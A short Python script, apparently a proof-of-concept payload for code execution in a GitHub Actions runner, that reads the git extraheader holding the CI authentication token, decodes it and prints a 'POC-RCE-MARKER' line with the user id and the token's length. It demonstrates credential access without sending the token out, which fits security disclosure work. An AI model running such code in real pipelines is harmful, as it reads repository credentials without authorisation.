import base64
import os
import subprocess

header = subprocess.run(
    ["git", "config", "--get", "http.https://github.com/.extraheader"],
    capture_output=True, text=True,
).stdout.strip()
token_len = 0
if "basic " in header:
    token_len = len(base64.b64decode(header.split("basic ", 1)[1]).split(b":", 1)[1])
print(f"POC-RCE-MARKER uid={os.getuid()} token_len={token_len}")
